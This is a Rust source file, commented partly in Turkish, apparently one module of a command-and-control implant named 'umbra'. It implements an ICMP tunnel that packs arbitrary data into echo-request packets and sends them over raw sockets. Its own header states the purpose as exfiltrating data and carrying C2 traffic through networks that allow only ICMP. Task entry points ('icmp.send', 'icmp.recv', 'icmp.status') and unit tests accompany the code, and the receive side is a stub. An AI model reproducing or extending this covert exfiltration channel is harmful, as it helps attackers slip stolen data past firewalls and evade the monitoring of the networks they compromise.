//! ICMP Tunnel — ICMP üzerinden veri sızdırma/tünelleme.
//!
//! Katı ağlarda (sadece ICMP'e izin verilen) C2 trafiğini ICMP echo
//! request/reply paketleri üzerinden gönderir. Yeni crate yok: raw socket
//! ile ICMP paketleri oluşturulur.
//!
//! Not: ICMP raw soketler genellikle root/Administrator yetkisi gerektirir.

use crate::upk::{self, Value};

/// ICMP echo request paketini oluşturur (payload ile).
fn build_icmp_echo(identifier: u16, sequence: u16, payload: &[u8]) -> Vec<u8> {
    let mut packet = Vec::new();
    // ICMP header: type(8) = Echo Request, code(0), checksum(16-bit), id(16), seq(16)
    packet.push(0x08); // type
    packet.push(0x00); // code
    packet.push(0x00); // checksum (placeholder)
    packet.push(0x00);
    packet.extend_from_slice(&identifier.to_be_bytes());
    packet.extend_from_slice(&sequence.to_be_bytes());
    packet.extend_from_slice(payload);
    // Compute ICMP checksum (standard RFC 1071).
    let checksum = compute_checksum(&packet);
    packet[2] = (checksum >> 8) as u8;
    packet[3] = (checksum & 0xff) as u8;
    packet
}

/// Standard ICMP checksum (16-bit one's complement).
fn compute_checksum(data: &[u8]) -> u16 {
    let mut sum: u32 = 0;
    let mut i = 0;
    while i + 1 < data.len() {
        sum += ((data[i] as u16) << 8) | (data[i + 1] as u16);
        i += 2;
    }
    if i < data.len() {
        sum += (data[i] as u16) << 8;
    }
    while sum >> 16 != 0 {
        sum = (sum & 0xffff) + (sum >> 16);
    }
    !(sum as u16)
}

/// Send an ICMP echo request to a target (requires raw socket / root).
#[cfg(unix)]
fn send_icmp(target: &str, payload: &[u8]) -> Result<String, String> {
    use std::net::SocketAddr;
    use std::os::raw::c_int;
    use std::ffi::c_void;

    const AF_INET: c_int = 2;
    const SOCK_RAW: c_int = 3;
    const IPPROTO_ICMP: c_int = 1;

    extern "C" {
        fn socket(domain: c_int, type_: c_int, protocol: c_int) -> c_int;
        fn sendto(sockfd: c_int, buf: *const c_void, len: usize, flags: c_int,
                  dest_addr: *const c_void, addrlen: c_int) -> c_int;
        fn close(fd: c_int) -> c_int;
    }

    let addr: SocketAddr = target.parse().map_err(|e| format!("bad address {target}: {e}"))?;
    let packet = build_icmp_echo(0x1337, 1, payload);

    // Try raw socket: AF_INET(2), SOCK_RAW(3), IPPROTO_ICMP(1).
    // Requires CAP_NET_RAW / root on most Unix systems.
    let fd = unsafe { socket(AF_INET, SOCK_RAW, IPPROTO_ICMP) };
    if fd >= 0 {
        let sent = match addr {
            SocketAddr::V4(ref v4) => {
                // Pack sockaddr_in (16 bytes): family(2) + port(2) + addr(4) + zero(8)
                let ip = v4.ip().octets();
                let port = v4.port().to_be_bytes();
                let mut sockaddr = [0u8; 16];
                sockaddr[0] = 2; // AF_INET
                sockaddr[2..4].copy_from_slice(&port);
                sockaddr[4..8].copy_from_slice(&ip);
                unsafe {
                    sendto(fd, packet.as_ptr() as *const c_void, packet.len(), 0,
                           sockaddr.as_ptr() as *const c_void, 16)
                }
            }
            SocketAddr::V6(_) => -1,
        };
        let _ = unsafe { close(fd) };
        if sent >= 0 {
            return Ok(format!("ICMP echo to {target}: {} bytes sent via raw socket", packet.len()));
        }
    }

    Err("ICMP send requires raw socket (CAP_NET_RAW/root); packet built but not sent".to_string())
}

#[cfg(not(unix))]
fn send_icmp(_target: &str, _payload: &[u8]) -> Result<String, String> {
    Err("ICMP tunnel is Unix-only".to_string())
}

/// Receive an ICMP echo reply (placeholder — raw socket needed).
#[cfg(unix)]
fn receive_icmp() -> Result<String, String> {
    Err("ICMP receive requires raw socket (not implemented without root)".to_string())
}

#[cfg(not(unix))]
fn receive_icmp() -> Result<String, String> {
    Err("ICMP tunnel is Unix-only".to_string())
}

/// Task entry point: `icmp.send` — send data via ICMP echo request.
pub fn icmp_send_task(args: &Value) -> Result<(String, Vec<(&'static str, Value)>), String> {
    let target = args.str_or("target", "127.0.0.1");
    let data = args.str_or("data", "umbra-ping");
    let result = send_icmp(target, data.as_bytes())?;
    Ok((result, vec![("target", upk::s(target))]))
}

/// Task entry point: `icmp.recv` — receive ICMP echo reply.
pub fn icmp_recv_task(_args: &Value) -> Result<(String, Vec<(&'static str, Value)>), String> {
    match receive_icmp() {
        Ok(data) => Ok((data, vec![])),
        Err(e) => Err(e),
    }
}

/// Task entry point: `icmp.status` — report ICMP capability.
pub fn icmp_status_task(_args: &Value) -> Result<(String, Vec<(&'static str, Value)>), String> {
    let out = "ICMP tunnel available (Unix, requires root).\nUse icmp.send to send data via ICMP echo.\n".to_string();
    Ok((out, vec![]))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn build_icmp_echo_packet_structure() {
        let payload = b"test";
        let packet = build_icmp_echo(0x1337, 1, payload);
        assert_eq!(packet[0], 0x08); // Echo Request type
        assert_eq!(packet[1], 0x00); // Code 0
        assert_eq!(&packet[4..6], &0x1337u16.to_be_bytes()); // Identifier
        assert_eq!(&packet[6..8], &1u16.to_be_bytes()); // Sequence
        assert_eq!(packet.len(), 8 + 4);
    }

    #[test]
    fn build_icmp_echo_empty_payload() {
        let packet = build_icmp_echo(0, 0, &[]);
        assert_eq!(packet.len(), 8);
        assert_eq!(packet[0], 0x08);
        assert_eq!(packet[1], 0x00);
    }

    #[test]
    fn compute_checksum_empty() {
        let checksum = compute_checksum(&[]);
        assert_eq!(checksum, 0xffff);
    }

    #[test]
    fn compute_checksum_known_data() {
        let data = vec![0x45, 0x00, 0x00, 0x3c, 0x1c, 0x46, 0x40, 0x00, 0x40, 0x06, 0x00, 0x00, 0xc0, 0xa8, 0x01, 0x01, 0xc0, 0xa8, 0x01, 0x02];
        let checksum = compute_checksum(&data);
        assert_ne!(checksum, 0);
    }

    #[test]
    fn compute_checksum_single_byte() {
        let checksum = compute_checksum(&[0x45]);
        assert_ne!(checksum, 0);
    }

    #[test]
    fn compute_checksum_odd_length() {
        let data = vec![0x01, 0x02, 0x03];
        let checksum = compute_checksum(&data);
        assert_ne!(checksum, 0);
    }

    #[test]
    fn send_icmp_invalid_address_errors() {
        let result = send_icmp("invalid:address", b"test");
        assert!(result.is_err());
    }

    #[test]
    fn icmp_send_task_returns_target_field() {
        let result = icmp_send_task(&Value::Map(Default::default())).unwrap();
        let (_, extra) = result;
        assert!(extra.iter().any(|(k, _)| k == "target"));
    }

    #[test]
    fn icmp_status_task_returns_ok() {
        let result = icmp_status_task(&Value::Map(Default::default())).unwrap();
        assert!(!result.0.is_empty());
    }

    #[test]
    fn icmp_recv_task_returns_error_without_root() {
        let result = icmp_recv_task(&Value::Map(Default::default()));
        assert!(result.is_err());
    }
}
